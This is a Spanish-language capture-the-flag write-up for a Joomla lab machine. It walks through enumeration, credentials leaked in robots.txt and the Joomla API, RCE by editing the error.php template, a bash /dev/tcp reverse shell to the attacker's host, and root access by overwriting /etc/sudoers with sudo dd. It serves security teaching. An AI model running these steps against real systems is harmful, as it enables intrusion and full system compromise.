# Candy
Laboratorio para practicar la explotación de un CMS Joomla, accediendo al panel de administración e inyectando una reverse shell.
# Write-up — Hacking en Joomla (DockerLabs)

> Máquina vulnerable basada en **Joomla** desplegada sobre Docker.
> Recorrido completo del compromiso: reconocimiento → intrusión → escalada de privilegios hasta **root**.
>
> **Objetivo:** `172.17.0.2`

---

## 🕵️ Reconocimiento

### 1. Escaneo de puertos con Nmap

Empezamos la máquina lanzando un escaneo completo de puertos con **Nmap**.

```bash
sudo nmap -p- -sS -sCV --min-rate 3000 --open $target
```

**Salida:**

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd
MAC Address: 76:31:EB:D4:90:9F (Unknown)

Nmap done: 1 IP address (1 host up) scanned
```

Solo está abierto el puerto **80 (HTTP)**, así que todo el ataque irá por la web.

![Escaneo nmap](images/01-nmap-y-reverse-shell.png)

### 2. Escaneo del CMS con JoomScan

Como la web es un **Joomla**, usamos la herramienta específica **JoomScan** para enumerar el CMS.

```bash
joomscan --url http://172.17.0.2
```

**Salida (resumen):**

```
[+] Detecting Joomla Version
[++] Joomla 4.x
[+] Checking Directory Listing
[+] Checking robots.txt existing
[++] robots.txt is found
     path : http://172.17.0.2/robots.txt
[+] Finding common backup files name
[+] Finding common log files name
[+] Checking sensitive config.php.x file
```

JoomScan nos confirma que es un **Joomla** y nos señala, entre otras cosas, la existencia del `robots.txt`.

### 3. Análisis del robots.txt

Revisamos el `robots.txt`, un archivo típico donde el administrador lista rutas.

```
http://172.17.0.2/robots.txt
```

**Contenido completo:**

```
# If the Joomla site is installed within a folder
# eg www.example.com/joomla/ then the robots.txt file
# MUST be moved to the site root
# eg www.example.com/robots.txt
# AND the joomla folder name MUST be prefixed to all of the
# paths.
# eg the Disallow rule for the /administrator/ folder MUST
# be changed to read
# Disallow: /joomla/administrator/
#
# For more information about the robots.txt standard, see:
# https://www.robotstxt.org/orig.html

User-agent: *
Disallow: /administrator/
Disallow: /api/
Disallow: /bin/
Disallow: /cache/
Disallow: /cli/
Disallow: /components/
Disallow: /includes/
Disallow: /installation/
Disallow: /language/
Disallow: /un caramelo
Disallow: /libraries/
Disallow: /logs/
Disallow: /modules/
Disallow: /plugins/
Disallow: /tmp/


admin:c2FubHVpczEyMzQ1
```

![Contenido de robots.txt](images/03-robots-txt.png)

Al final del archivo aparece algo que **no es nativo de Joomla**: un usuario `admin` junto a una cadena codificada. (La ruta `Disallow: /un caramelo` es un señuelo para despistar.)

### 4. Fuga de información por la API (v1)

Joomla expone una API REST en `/api/index.php/v1/`. Consultamos el endpoint de configuración, que devuelve información sensible sin necesidad de autenticarnos.

```
http://172.17.0.2/api/index.php/v1/config/application?public=true
```

**Datos relevantes de la respuesta:**

```json
"sitename":   "TLuisillo_o",
"dbtype":     "mysqli",
"host":       "localhost",
"user":       "joomla_user",
"password":   "luisillo123456",
"db":         "joomla_db",
"dbprefix":   "umo54_"
```

![Fuga de configuración por la API v1](images/04-api-v1-config.png)

También podemos enumerar los usuarios del CMS por la misma API:

```
http://172.17.0.2/api/index.php/v1/users?public=true
```

```json
"name":        "admin",
"username":    "admin",
"group_names": "Super Users"
```

Confirmamos que el usuario administrador es **`admin`** (grupo Super Users).

### 5. Obtención de la contraseña

La cadena que acompañaba a `admin` en el `robots.txt` está en **Base64**. La decodificamos para obtener la contraseña en claro.

```bash
echo 'c2FubHVpczEyMzQ1' | base64 -d
# sanluis12345
```

> También se puede usar **CyberChef** con la opción **Magic** (https://gchq.github.io/CyberChef/) para detectar y revertir la codificación automáticamente.

### 6. Acceso al panel de administración

Con el usuario `admin` y la contraseña obtenida entramos al panel situado en `/administrator`.

```
http://172.17.0.2/administrator
Username: admin
Password: sanluis12345
```

![Panel de login de Joomla](images/02-panel-login.png)

Entramos como **Super User**, con control total sobre el CMS.

---

## 🚪 Intrusión

### 7. RCE editando una plantilla

Dentro del panel navegamos a **System > Administrator Templates > Atum Details > error.php**. Editamos el fichero `error.php` e insertamos un **one-liner** PHP para conseguir ejecución de comandos.

![Edición de la plantilla error.php](images/05-rce-plantilla.png)

Comprobamos que funciona llamando al fichero con el parámetro `?cmd=id`:

```
http://172.17.0.2/administrator/templates/atum/error.php?cmd=id
```

La respuesta nos devuelve el `id`, así que tenemos **ejecución remota de comandos**.

### 8. Shell inversa

Nos ponemos en escucha con **netcat** en el puerto `4444` desde la máquina atacante:

```bash
nc -lnvp 4444
```

Y lanzamos la shell inversa a través de la misma vía:

```
http://172.17.0.2/administrator/templates/atum/error.php?cmd=bash -c "bash -i >%26 /dev/tcp/172.17.0.1/4444 0>%261"
```

Recibimos la conexión como el usuario **`www-data`**.

---

## 🔓 Escalada de Privilegios

Ya dentro de la máquina, tratamos la TTY y probamos los comandos típicos (`sudo -l` y búsqueda de SUID) por si hubiera algún permiso mal configurado.

```bash
sudo -l
find / -perm -4000 -ls 2>/dev/null
```

No encontramos nada por los caminos habituales, ni tampoco en directorios como `/tmp`, `/srv`, `/opt` o `/mnt`. Ampliando la búsqueda a ficheros de texto damos con uno interesante:

```bash
find / -name '*.txt' -ls 2>/dev/null
```

Se trata de `otro_caramelo.txt`, que contiene la contraseña del usuario `luisillo`: `luisillosuperpassword`.

```bash
cat /var/backups/hidden/otro_caramelo.txt
```

Con esa credencial saltamos al usuario `luisillo`:

```bash
su luisillo
```

En su home hay un fichero oculto `.otro_caramelo` con el mismo contenido, pero lo útil aparece al revisar `sudo -l`: `luisillo` puede ejecutar el binario `dd` como root.

```bash
sudo -l
```

`dd` ejecutado como root permite **escribir sobre cualquier fichero del sistema**. Lo aprovechamos para inyectar una regla en `/etc/sudoers` que nos permita ejecutar cualquier binario como root.

```bash
echo 'luisillo ALL=(ALL:ALL) ALL' | sudo /bin/dd of=/etc/sudoers
```

Finalmente, con `sudo bash -p` conseguimos una shell como **root**.

```bash
sudo bash -p
```

🏁 **Máquina comprometida por completo.**

---

> ⚠️ **Aviso legal:** este write-up corresponde a un entorno de laboratorio controlado y de uso educativo (DockerLabs). Realizar estas acciones sobre sistemas sin autorización explícita es ilegal.
